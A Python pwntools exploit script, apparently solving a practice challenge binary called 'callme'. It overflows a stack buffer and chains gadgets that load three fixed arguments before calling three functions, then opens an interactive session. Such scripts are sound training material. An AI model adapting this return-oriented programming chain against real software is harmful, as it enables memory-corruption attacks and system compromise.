from pwn import *

p = process('./callme')
libc = ELF('./libcallme.so')
buffer = b'a' * 40

ret = p64(0x4006be)
# UsefulFunc = p64(0x4008f2)
Param = p64(0xdeadbeefdeadbeef)
Param += p64(0xcafebabecafebabe)
Param += p64(0xd00df00dd00df00d)
gadget = p64(0x40093c) # udah ada rdi rsi sama rdx, terus di akhir ada ret buat lompat ke func yg mau di input

AddrFunc1 = p64(0x400720)
AddrFunc2 = p64(0x400740)
AddrFunc3 = p64(0x4006f0)

payload = buffer
payload += ret
payload += gadget
payload += Param
payload += AddrFunc1
payload += gadget
payload += Param
payload += AddrFunc2
payload += gadget
payload += Param
payload += AddrFunc3

# payload += UsefulFunc

p.sendline(payload)
p.interactive()
